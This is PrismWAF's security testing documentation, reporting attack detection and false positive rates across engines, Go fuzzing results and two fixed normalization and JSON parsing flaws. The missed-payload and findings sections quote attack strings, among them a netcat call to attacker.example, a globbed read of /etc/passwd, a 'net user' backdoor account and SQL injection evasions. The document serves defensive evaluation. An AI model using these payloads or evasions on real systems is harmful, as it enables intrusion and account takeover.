# Security testing

How well PrismWAF detects attacks, how often it blocks legitimate
requests, and how its input handling holds up against arbitrary data.

- [Summary](#summary)
- [Detection and false positives](#detection-and-false-positives):
  [method](#method), [results](#results), [what is missed](#what-is-missed),
  [false positives](#false-positives), [choosing an engine](#choosing-an-engine)
- [Fuzzing](#fuzzing)
- [Findings and fixes](#findings-and-fixes)
- [Limitations](#limitations)
- [Reproducing](#reproducing)

The full tables, with every missed payload and every blocked legitimate
value, are in [Detection results](detection-results.md). The same
evaluation run against ModSecurity is in
[Comparison with ModSecurity](modsecurity-comparison.md#detection), and
against Coraza's own middleware in
[Comparison with Coraza](coraza-comparison.md#detection), and against nginx
alone in [Comparison with nginx alone](nginx-comparison.md#detection).

## Summary

2026-12-20, PrismWAF with OWASP CRS 4.25.0, 267 attack payloads and 220
legitimate values (plus 27 values of developer content), each sent in
several places of a request:

| Engine | Attacks blocked | SQL injection | XSS | Legitimate requests blocked |
|--------|----------------:|--------------:|----:|----------------------------:|
| `builtin` (default) | 84.5 % | 68.3 % | 98.8 % | **0.0 %** |
| `crs`, paranoia level 1 | 92.7 % | 95.2 % | 98.8 % | 0.9 % |
| `crs`, paranoia level 2 | 96.1 % | 98.8 % | 98.8 % | 11.4 % |
| `both` (built-in + CRS level 1) | **97.7 %** | **98.8 %** | **100 %** | 0.9 % |

- **`both` detects the most** at the false positive rate of the CRS at
  level 1: the two engines miss different payloads.
- **The built-in signatures block no legitimate input** of the test set,
  and are 7 to 100 times cheaper than the CRS
  ([Performance](performance.md)), but miss a third of the SQL injection
  payloads, mostly blind and numeric ones (`1 OR 1=1`,
  `AND SUBSTRING(...)`).
- **Paranoia level 2** blocks one legitimate request in nine, e.g.
  `3 < 5`, `C# and .NET` or `red dress`; use it only with tuning (see
  [OWASP Core Rule Set](crs.md#paranoia-level)).
- **Fuzzing** of 13 parsers and decoders with Go's fuzzer found two
  problems in the normalization and the JSON parser, now fixed: see
  [Findings and fixes](#findings-and-fixes).

## Detection and false positives

### Method

The test set is in [`evaluation/testdata`](../evaluation/testdata):

| Attacks (`attacks/`) | Payloads | Examples |
|----------------------|---------:|----------|
| `sqli` | 83 | tautologies, `UNION`, stacked queries, time-based, boolean and error-based blind, out-of-band, comment, case, encoding and fullwidth obfuscation, for MySQL, PostgreSQL, SQL Server, Oracle and SQLite |
| `xss` | 84 | `<script>`, event handlers, `javascript:` and `data:` URLs, SVG and MathML, attribute breaking, HTML entities, JavaScript escapes, nested and fullwidth encoding, AngularJS templates |
| `path-traversal` | 34 | `../` and `..\`, URL, double and overlong UTF-8 encoding, NUL bytes, absolute paths, `file://`, `php://`, UNC paths |
| `command-injection` | 39 | `;`, `\|`, `&&`, backticks and `$()`, reverse shells, `$IFS` and quoting tricks, PowerShell and `cmd` |
| `log4shell` | 17 | every JNDI protocol, nested lookups (`${lower:j}`, `${::-j}`, `${env:...}`, `${date:...}`), URL encoding |
| `xxe` | 10 | external entities (file, HTTP, `php://`, `expect://`), parameter entities, external DTDs, entity expansion, XInclude |

| Legitimate input (`benign/`) | Values | Examples |
|------------------------------|-------:|----------|
| `search` | 50 | shop and web searches |
| `prose` | 50 | reviews and messages with words such as *select*, *union*, *drop*, *script*, *alert*, *exec* |
| `names-and-symbols` | 50 | `O'Brien`, `Ben & Jerry's`, `100% cotton`, `3 < 5`, addresses, emails, prices, dates |
| `multilingual` | 31 | Japanese (also half-width and fullwidth), Chinese, Korean, Arabic, Hebrew, Cyrillic, Thai, emoji |
| `identifiers` | 39 | UUIDs, JWTs, Base64 tokens, hashes, URLs, file paths, IP addresses, version numbers, query strings |
| `technical` | 27 | developer content that legitimately contains SQL, HTML or shell syntax, e.g. *How do I write SELECT * FROM users in Go?* |

The payloads were written for this evaluation from public references
(OWASP Testing Guide and XSS Filter Evasion Cheat Sheet, PortSwigger
cheat sheets), not from PrismWAF's signatures, and were not changed after
the first run.

Each value is sent through the [Go middleware](library.md), with the
headers of a browser, in a query parameter (`/search?q=`), a form field
and a JSON field. Log4Shell payloads are also sent as `User-Agent`, XXE
payloads as an XML body. A request counts as blocked if it does not reach
the application. Four engines are compared: the built-in signatures, the
CRS at paranoia levels 1 and 2 (anomaly threshold 5), and both together.

### Results

Blocked attack requests, over every placement:

| Attack type | `builtin` | `crs` PL1 | `crs` PL2 | `both` |
|-------------|----------:|----------:|----------:|-------:|
| SQL injection | 68.3 % | 95.2 % | 98.8 % | 98.8 % |
| XSS | 98.8 % | 98.8 % | 98.8 % | 100.0 % |
| Path traversal | 88.2 % | 94.1 % | 97.1 % | 97.1 % |
| Command injection | 74.4 % | 76.9 % | 89.7 % | 89.7 % |
| Log4Shell | 100.0 % | 100.0 % | 100.0 % | 100.0 % |
| XXE | 100.0 % | 0.0 % | 0.0 % | 100.0 % |
| **All** | **84.5 %** | **92.7 %** | **96.1 %** | **97.7 %** |

The placement makes almost no difference: each engine detects the same
payloads in a query parameter, a form field and a JSON field, except one
form-encoded SQL injection (`'+OR+'1'%3d'1`) that is plain text in JSON.
Per placement results are in
[Detection results](detection-results.md#detection-rate-by-placement).

Blocked legitimate requests:

| Input | `builtin` | `crs` PL1 | `crs` PL2 | `both` |
|-------|----------:|----------:|----------:|-------:|
| Search | 0.0 % | 0.0 % | 4.0 % | 0.0 % |
| Prose | 0.0 % | 2.0 % | 16.0 % | 2.0 % |
| Names and symbols | 0.0 % | 0.0 % | 18.0 % | 0.0 % |
| Multilingual | 0.0 % | 0.0 % | 3.2 % | 0.0 % |
| Identifiers | 0.0 % | 2.6 % | 12.8 % | 2.6 % |
| **All of the above** | **0.0 %** | **0.9 %** | **11.4 %** | **0.9 %** |
| Technical content | 18.5 % | 40.7 % | 77.8 % | 44.4 % |

### What is missed

**Built-in signatures** (42 of 267 payloads):

- SQL injection without a typical keyword pair or quote pattern: numeric
  tautologies (`1 OR 1=1`, `1 AND 1=1`), boolean blind queries with
  functions (`AND SUBSTRING(@@version,1,1)='5'`,
  `AND LENGTH(database())=8`, `AND EXISTS(SELECT ...)`), stacked
  `DELETE` and `INSERT`, Oracle and SQLite functions
  (`DBMS_PIPE.RECEIVE_MESSAGE`, `UTL_HTTP.REQUEST`, `randomblob`).
- Command injection with commands outside the signatures (`& whoami`,
  `; sleep 10`, `; ping -c 10`, `| nc`, `net user`) and shell globbing
  (`/bin/c?t /etc/pass??`).
- Path traversal to UNC paths (`\\attacker.example\share`) and PHP
  wrappers (`php://filter`, `php://input`).
- `<link rel=import>` (an obsolete HTML import, no longer supported by
  browsers).

**CRS at level 1** (26 payloads) misses all XXE payloads, for which it has
no rules; short command injections (`; id`, `| id`, `` `id` ``); payloads
that are URL-encoded twice (`%253Cscript%253E`, `%2527%2520OR...`), which
the built-in signatures decode; and a few SQL injections
(`admin' #`, `COPY ... TO PROGRAM`).

**Both** (6 payloads) still miss `127.0.0.1 | nc attacker.example 4444`,
`%0aid`, `;/bin/c?t /etc/pass??`, `& net user evil P@ssw0rd /add`,
`\\attacker.example\share\x` and `1 AND 1=CASE WHEN 1=1 THEN 1 ELSE 0 END`.

Every missed payload is listed in
[Detection results](detection-results.md#missed-attacks).

### False positives

- **Built-in signatures:** none outside technical content. In technical
  content, 5 of 27 values: mentions of `<script>`, `alert()`,
  `innerHTML`, `/etc/hosts` and `../config`.
- **CRS at level 1:** 2 of 220 values, each in every placement:
  `http://localhost:3000/api/v1/users` (rule 934110, SSRF to a local
  address) and `Version 2.0 is out; update now.` (rules 932370 and
  942350, which read `; update` as a command or SQL statement).
- **CRS at level 2:** 25 of 220 values, among them `3 < 5`, `I <3 NY`,
  `€25,00`, `C# and .NET`, `red dress`, `Echo Park is a neighborhood in
  Los Angeles.`, a Base64 token and ordinary URLs.

Sites where users write about code, such as forums or support tickets,
should leave those fields out of inspection or add
[CRS exclusions](crs.md#rule-exclusions) for them.

### Choosing an engine

| Need | Engine |
|------|--------|
| Lowest latency and no false positives on ordinary input; SQL injection is also prevented in the application (prepared statements) | `builtin` |
| Broad coverage at little extra false positive risk | `both` |
| Highest detection, with time to tune exclusions | `both` or `crs` with `-crs-paranoia-level 2`, in [detection mode](audit-log.md) first |

## Fuzzing

Go's built-in fuzzer generated random and mutated inputs for every part
that reads data from clients. Each target checks properties, not only
that nothing panics:

| Target | Package | Property | Executions | Result |
|--------|---------|----------|-----------:|--------|
| `FuzzNormalize` | `internal/normalize` | The result is lower case, has no control characters and single spaces, as the signatures expect | 2,892,797 | No failure |
| `FuzzDecodeBase64` | `internal/normalize` | Only valid UTF-8 is returned | 11,417,988 | No failure |
| `FuzzInspect` | `internal/waf` | Arbitrary path, query, header, content type, content encoding and body: no panic, and the body for the backend is unchanged | 250,023 | No failure |
| `FuzzInspectEncoded` | `internal/waf` | A detected value is still detected with every byte percent-encoded | 101,417 | [Finding 1](#findings-and-fixes), fixed; no failure since |
| `FuzzWalkJSON` | `internal/waf` | Accepts exactly what `encoding/json` accepts, and visits every key and string it decodes | 1,161,464 | [Finding 2](#findings-and-fixes), fixed; no failure since |
| `FuzzWalkXML` | `internal/waf` | No panic | 1,395,293 | No failure |
| `FuzzClientIP` | `internal/waf` | The client address is the peer, or for trusted proxies an address from `X-Forwarded-For`; untrusted peers cannot choose it | 1,260,506 | No failure |
| `FuzzWalk` | `internal/grpc` | Protobuf messages with and without a schema: every string the protobuf library decodes is visited | 2,624,700 | No failure |
| `FuzzReader` | `internal/grpc` | gRPC and gRPC-Web text streams, compressed or not: the bytes passed on are the bytes read | 3,475,975 | No failure |
| `FuzzCheck` | `internal/graphql` | GraphQL requests as JSON and `application/graphql`: no panic | 4,841,520 | No failure |
| `FuzzParseRule` | `internal/ratelimit` | Accepted rules have a positive limit, window and refill interval, and print back to the same rule | 6,988,264 | No failure |
| `FuzzCleanPath` | `internal/ratelimit` | The path is absolute and does not change when cleaned again, so no variant escapes its rule | 6,491,138 | No failure |
| `FuzzParsePrefixes` | `internal/ratelimit` | Only valid prefixes are returned | 5,579,271 | No failure |

Each target ran for 3 minutes after the fixes, on Linux (aarch64, 2 vCPUs)
with Go 1.25. A first round of 20 seconds each, before the fixes, found
the two problems below.

`FuzzInspectEncoded` also reported `"<sCript\x000"`: only the raw value
matches, because NUL is removed after decoding (to join keywords split by
it), and `<script0` is no tag. Not an evasion; inputs with NUL are left
out of this property.

The inputs that found the problems below are kept in `testdata/fuzz` of
their packages, so `go test ./...` checks them on every run.

## Findings and fixes

| Finding | Found by | Impact | Fix |
|---------|----------|--------|-----|
| Normalization removed control characters, so `1%01UNION%01SELECT%01password%01FROM%01users` became `1unionselectpassword` and was not detected. The same for a lone `%A0` byte | `FuzzInspectEncoded` (`"0 UNION SELECT\x1e0"`) | SQL injection against SQL Server, which treats 0x01 to 0x1F as whitespace, or MySQL, which treats a lone 0xA0 byte as one, passed the built-in signatures | Control characters and invalid bytes now become spaces; NUL and zero-width characters, used to split keywords (`<scr%00ipt>`), are still removed. Tests: `TestNormalize`, `TestInspectDetectsEvasion` |
| The JSON parser accepted several documents in one body, such as `00` or `{"a":1} {"b":2}` | `FuzzWalkJSON` | None found: every string was still inspected. But a body that is not valid JSON should be inspected as a whole, as documented | A second document is an error, so such a body is inspected as text. Test: `TestWalkJSON` |

## Limitations

- **The test set is small and written by us.** 267 attacks and 247
  legitimate values show the strengths and gaps of each engine, but are no
  substitute for traffic of your application. Run your own traffic in
  [detection mode](audit-log.md) before blocking.
- **Detection is measured per request.** Rate limits, bans, bot protection
  and API schema validation, which stop many attacks on their own, are
  off in this evaluation.
- **Not every placement is tested:** the URL path, cookies and headers
  other than `User-Agent`, and multipart bodies are covered by the
  [E2E tests](testing.md) but not measured here.
- **A blocked request is not always a detected attack**, and a missed
  payload is not always exploitable: whether it does harm depends on the
  application.
- The CRS was run with the defaults of PrismWAF, without
  application-specific exclusions or rule packages (plugins).

## Reproducing

```sh
go test ./evaluation/                     # checks the detection and false positive rates against floors
PRISMWAF_EVAL_REPORT=../docs/detection-results.md go test -run TestReport ./evaluation/

go test ./internal/waf -run '^$' -fuzz '^FuzzInspect$' -fuzztime 3m   # one fuzz target
```

`go test` can fuzz one target of one package at a time. `TestDetection`
fails if a change lowers the detection rate of an engine below the
results above (with a small margin), or adds a false positive.
